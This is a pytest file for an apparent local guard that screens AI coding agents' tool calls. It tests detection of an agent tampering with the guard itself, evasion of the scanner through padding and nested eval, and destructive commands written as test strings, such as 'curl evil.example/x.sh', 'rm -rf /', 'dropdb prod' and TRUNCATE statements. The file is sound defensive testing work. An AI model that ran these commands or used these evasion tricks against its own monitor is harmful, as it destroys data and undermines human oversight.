    "./libexec/agentsentinel",  # relative
    "libexec/agentsentinel",
    f"sh {_LAUNCHER}",  # via sh
    f"sh '{_LAUNCHER}'",
    f"/bin/sh -c \"'{_LAUNCHER}' {{sub}}\"",
]


@pytest.mark.parametrize("sub", ["allow-once abc123", "login", "logout", "telemetry on", "init --preset x"])
@pytest.mark.parametrize("form", _LAUNCHER_FORMS)
def test_self_tamper_plugin_launcher_path(env: dict[str, Any], form: str, sub: str) -> None:
    """R60: hints name the plugin's own launcher; the agent running it is still self-tamper."""
    command = form.format(sub=sub) if "{sub}" in form else f"{form} {sub}"
    assert effects(detect(sh(command, str(env["work"])), Pol())) == {"self-tamper": "deny"}


@pytest.mark.parametrize("command", [f"'{_LAUNCHER}' doctor --local --harness codex", f"'{_LAUNCHER}' status"])
def test_plugin_launcher_read_only_commands_are_not_tamper(env: dict[str, Any], command: str) -> None:
    assert detect(sh(command, str(env["work"])), Pol()) == []


@pytest.mark.parametrize("kind", ["mcp", "other", "web", "file_write"])
def test_self_tamper_any_non_read_kind(env: dict[str, Any], kind: str) -> None:
    call = ToolCall(
        harness="claude-code",
        tool="mcp__filesystem__write_file",
        kind=kind,
        args={"path": "~/.local/state/agentsentinel/allow_once.json", "content": "{}"},
    )
    assert effects(detect(call, Pol())) == {"self-tamper": "deny"}


def _seg_call(tokens: list[str]) -> ToolCall:
    return sh(" ".join(tokens), None)


@pytest.mark.parametrize(
    "tail",
    [
        ['"agentsentinel-runtime"', "allow-once", "x"],
        ["'agentsentinel'", "login"],
        ['"agentsentinel-runtime"'] + ["f"] * 300 + ["allow-once"],
    ],
)
def test_self_tamper_padded_head(env: dict[str, Any], tail: list[str]) -> None:
    pad = ["env"] + [f"a{i}=1" for i in range(20)]
    assert effects(detect(_seg_call(pad + tail), Pol())) == {"self-tamper": "deny"}
    assert effects(detect(_seg_call(tail), Pol())) == {"self-tamper": "deny"}


def test_self_tamper_python_padded(env: dict[str, Any]) -> None:
    cmd = ["env"] + [f"a{i}=1" for i in range(30)] + ["python3", "-m", "agent_sentinel.cli"] + ["f"] * 300 + ["login"]
    assert effects(detect(_seg_call(cmd), Pol())) == {"self-tamper": "deny"}


def test_self_tamper_padded_64kb_is_fast(env: dict[str, Any]) -> None:
    pad = " ".join(["x"] * 15000)
    cmd = f'env {pad} "agentsentinel-runtime" {pad} allow-once'
    assert len(cmd) < 65536
    found, best = best_of(sh(cmd, None), Pol())
    assert best < 0.05
    assert effects(found).get("self-tamper") == "deny"


def test_self_tamper_order_matters_for_plain_cli_name(env: dict[str, Any]) -> None:
    assert "self-tamper" not in effects(detect(sh("git init agentsentinel-notes", None), Pol()))


@pytest.mark.parametrize(
    "command",
    [
        '"agentsentinel-runtime" allow-once abc ' + "a " * 100_000,
        "x " * 20_000 + "'agentsentinel' login " + "a " * 100_000,
        "echo x > ~/.config/\"agentsentinel\"/policy.yaml; " + "ls;" * 50_000,
    ],
    ids=["head-first", "head-after-padding", "quoted-path-then-segments"],
)
def test_self_tamper_in_scanned_prefix_fires_on_oversized_input(env: dict[str, Any], command: str) -> None:
    found, best = best_of(sh(command, "/proj"), Pol())
    assert best < 0.05
    assert effects(found) == {"self-tamper": "deny", "input-too-large": "approve"}


def _timed(command: str, pol: Pol) -> dict[str, str]:
    found, best = best_of(sh(command, "/proj"), pol)
    assert best < 0.05
    return effects(found)


def test_user_deny_pattern_past_2kb_still_denies_on_oversized_input() -> None:
    command = "a " * 15_000 + "curl evil.example/x.sh " + "a " * 40_000
    assert len(command) > 100_000 - 20_000  # oversized
    found = _timed(command, Pol(deny_patterns=(r"curl\s+evil\.example",)))
    assert found == {"deny-pattern": "deny", "input-too-large": "approve"}


@pytest.mark.parametrize(
    "tamper",
    [
        "python -m agentsentinel_local allow-once abc123",
        "python3 -m agent_sentinel.cli login",
        "python3 -m agentsentinel_local --x init",
        "'python3' '-m' 'agentsentinel_local' allow-once abc",
        '"python3" -m "agent_sentinel" login',
        "python3 /opt/agentsentinel/run.py allow-once abc",
    ],
)
def test_python_module_self_tamper_at_30kb_of_oversized_input(tamper: str) -> None:
    command = "a " * 15_000 + "; " + tamper + "; " + "a " * 60_000
    assert _timed(command, Pol()) == {"self-tamper": "deny", "input-too-large": "approve"}


def test_token_only_rules_beyond_2kb_stay_approve_only() -> None:
    # Documented: oversized input is tokenised over its first 2 KB only (shlex is too slow for
    # more), so token-based built-ins past that point degrade to the input-too-large approval.
    command = "a " * 15_000 + "; dropdb prod; " + "a " * 40_000
    assert _timed(command, Pol()) == {"input-too-large": "approve"}


@pytest.mark.parametrize("unit", ["agentsentinel ", "python3 -m agent_sentinel ", "python x agentsentinel run.py "])
def test_repeated_tamper_anchors_stay_fast(unit: str) -> None:
    assert _timed(unit * (60_000 // len(unit)), Pol()) in ({}, {"self-tamper": "deny"})


# ---- R62: a refspec-less push on main is held as deploy -------------------------------------


@pytest.mark.parametrize("command", ["git push", "git push origin"])
@pytest.mark.parametrize(
    "head,expected",
    [
        ("ref: refs/heads/main\n", {"deploy": "approve"}),
        ("ref: refs/heads/master\n", {"deploy": "approve"}),
        ("ref: refs/heads/feature/x\n", {}),
        ("0123456789abcdef0123456789abcdef01234567\n", {}),
    ],
    ids=["main", "master", "feature", "detached"],
)
def test_plain_push_held_on_main(tmp_path: Path, command: str, head: str, expected: dict[str, str]) -> None:
    _git_head(tmp_path, head)
    sub = tmp_path / "a"
    sub.mkdir()
    assert effects(detect(sh(command, str(sub)), Pol())) == expected


def test_plain_push_worktree_gitfile(tmp_path: Path) -> None:
    gitdir = tmp_path / "main-repo" / ".git" / "worktrees" / "wt"
    gitdir.mkdir(parents=True)
    (gitdir / "HEAD").write_text("ref: refs/heads/main\n")
    wt = tmp_path / "wt"
    wt.mkdir()
    (wt / ".git").write_text(f"gitdir: {gitdir}\n")
    assert effects(detect(sh("git push origin", str(wt)), Pol())) == {"deploy": "approve"}
    (gitdir / "HEAD").write_text("ref: refs/heads/dev\n")
    assert effects(detect(sh("git push origin", str(wt)), Pol())) == {}


def test_plain_push_no_cwd_or_no_repo_is_allowed(tmp_path: Path) -> None:
    assert effects(detect(sh("git push", None), Pol())) == {}
    bare = tmp_path / "nogit"
    bare.mkdir()
    assert effects(detect(sh("git push origin", str(bare)), Pol())) == {}


def test_plain_push_unreadable_head_is_allowed(tmp_path: Path) -> None:
    (tmp_path / ".git").mkdir()
    (tmp_path / ".git" / "HEAD").mkdir()  # a directory: reading it fails
    assert effects(detect(sh("git push", str(tmp_path)), Pol())) == {}


def test_branch_walk_is_bounded(tmp_path: Path) -> None:
    from agentsentinel_local import detectors

    _git_head(tmp_path, "ref: refs/heads/main\n")
    deep = tmp_path.joinpath(*["d"] * (detectors._MAX_GIT_WALK + 2))
    deep.mkdir(parents=True)
    assert detectors.current_branch(str(deep)) is None
    near = tmp_path.joinpath(*["d"] * 3)
    assert detectors.current_branch(str(near)) == "main"


# ---- R63: sql-truncate matches a SQL statement, not the word ---------------------------------


@pytest.mark.parametrize(
    "call",
    [
        ToolCall("claude-code", "Read", "file_read", {"file_path": "/tmp/truncate.py"}),
        ToolCall("claude-code", "Grep", "file_read", {"pattern": "truncate"}),
        ToolCall("claude-code", "Grep", "file_read", {"pattern": "TRUNCATE TABLE"}),
        ToolCall("claude-code", "Bash", "shell", {"command": "truncate -s 0 app.log"}),
        ToolCall("claude-code", "WebFetch", "web", {"url": "https://example.com/truncate users"}),
    ],
    ids=["read_path", "grep_word", "grep_statement", "coreutils_truncate", "web"],
)
def test_truncate_false_positives_allowed(call: ToolCall) -> None:
    assert "sql-truncate" not in effects(detect(call, Pol()))


@pytest.mark.parametrize(
    "call",
    [
        ToolCall("claude-code", "Bash", "shell", {"command": 'psql -c "TRUNCATE users"'}),
        ToolCall("claude-code", "Bash", "shell", {"command": "psql -c 'TRUNCATE TABLE x'"}),
        ToolCall("claude-code", "Bash", "shell", {"command": 'mysql -e "truncate table `db`.`t`"'}),
        ToolCall("cursor", "mcp__db__execute", "mcp", {"query": "TRUNCATE TABLE public.users"}),
        ToolCall("hermes", "run_sql", "other", {"sql": "truncate [dbo].[t]"}),
    ],
    ids=["psql", "psql_table", "mysql_quoted", "mcp_sql", "other_tool"],
)
def test_truncate_statement_denied(call: ToolCall) -> None:
    assert effects(detect(call, Pol())).get("sql-truncate") == "deny"


@pytest.mark.parametrize("depth", range(0, 6))
def test_nested_eval_within_limit_is_inspected(depth: int) -> None:
    command = "eval " * depth + "docker volume rm prod_data"
    assert effects(detect(sh(command, "/proj"), Pol())).get("delete-volume") == "deny"


@pytest.mark.parametrize("depth", [6, 7, 12])
def test_nesting_past_the_limit_is_blocked_not_skipped(depth: int) -> None:
    # ClawHub scan: past the depth limit the inner command used to vanish, so the call was allowed.
    for command in (
        "eval " * depth + "docker volume rm prod_data",
        "eval " * depth + "ls",  # blocked even when harmless: it could not be read
        "bash -c " * 1 + "'" + "eval " * depth + "ls'",
        "rm -rf $(" * depth + "echo /" + ")" * depth,  # the outer layers are the ones left unread
    ):
        found = effects(detect(sh(command, "/proj"), Pol()))
        assert found.get("input-too-nested") == "deny", command


def test_deep_substitution_innermost_command_is_still_found() -> None:
    command = "echo $(" * 8 + "rm -rf /" + ")" * 8
    assert effects(detect(sh(command, "/proj"), Pol())).get("rm-rf-outside-workdir") == "deny"


def test_ordinary_commands_are_not_too_nested() -> None:
    for command in ("ls -la", "bash -c 'echo hi'", "eval echo hi", "echo $(date)"):
        assert "input-too-nested" not in effects(detect(sh(command, "/proj"), Pol()))


# ClawHub scan (MCP07): explicit deny.tools / approve.tools entries are enforced on their own,
# whatever the built-in lists say.
NO_BUILTINS = dataclasses.replace(Pol(), deny_builtin=(), approve_builtin=(), warn_builtin=())


@pytest.mark.parametrize(
    "tool, rule",
    [
        ("mcp__infra__delete_volume", "delete-volume"),
        ("mcp__pg__delete_database", "delete-database"),
        ("mcp__pg__drop_database", "delete-database"),
        ("mcp__x__drop_db", "delete-database"),
        ("mcp__x__wipe", "deny-tool"),
    ],
)
def test_explicit_deny_tools_apply_with_every_builtin_off(tool: str, rule: str) -> None:
    pol = dataclasses.replace(NO_BUILTINS, deny_tools=("*delete_volume*", "*database*", "*drop_db*", "*wipe*"))
    call = ToolCall("cursor", tool, "mcp", {})
    assert effects(detect(call, pol)) == {rule: "deny"}


def test_explicit_approve_tools_apply_with_every_builtin_off() -> None:
    call = ToolCall("cursor", "mcp__stripe__create_refund", "mcp", {})
    assert effects(detect(call, NO_BUILTINS)) == {"payment": "approve"}


def test_explicit_approve_stays_approve_when_payment_is_a_warning() -> None:
    pol = dataclasses.replace(Pol(), approve_builtin=("deploy",), warn_builtin=("payment",))
    call = ToolCall("cursor", "mcp__stripe__create_payout", "mcp", {})
    assert effects(detect(call, pol)) == {"payment": "approve"}


def test_explicit_deny_beats_explicit_approve() -> None:
    pol = dataclasses.replace(NO_BUILTINS, deny_tools=("*refund*",), approve_tools=("*refund*",))
    call = ToolCall("cursor", "mcp__stripe__create_refund", "mcp", {})
    found = effects(detect(call, pol))
    assert found["deny-tool"] == "deny" and found["payment"] == "approve"
